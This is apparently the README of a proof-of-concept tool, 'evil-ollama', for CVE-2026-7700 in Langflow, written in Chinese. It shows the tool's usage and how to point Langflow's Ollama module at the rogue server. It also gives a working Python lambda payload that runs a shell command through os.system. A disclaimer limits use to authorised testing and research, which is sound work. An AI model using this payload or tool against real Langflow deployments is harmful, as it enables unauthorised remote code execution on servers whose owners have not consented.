# evil-ollama for CVE-2026-7700 (受影响范围： Langflow ≥ 1.3.0 且 < 1.10.3)
# 快速开始(测试版本为 1.10.0)
    ./evill-ollama -h 
        Usage of ./evill-ollama:#        
            -ip string            
                 绑定ip (default "0.0.0.0")       
             -port int         
                 绑定端口 (default 11434)
   
启动evil-ollama，创建一个langflow流程如下图，并设置langflow中ollama模块的api url为evil-ollama的监听地址
![创建langflow流程](1.png)

执行前的tmp目录

![执行前](2.png)

发送pyload； 注意：在对话框中只能发送纯粹的lambda表达式，不能混入其他字符



    lambda x: __import__("os").system("id > /tmp/id.txt")




![发送pyload](3.png)

![成功执行](4.png)

## ⚠️ 免责声明

本项目仅用于**授权的安全测试、漏洞研究和教学**，请只在你自己拥有或已获得明确授权的环境中使用。
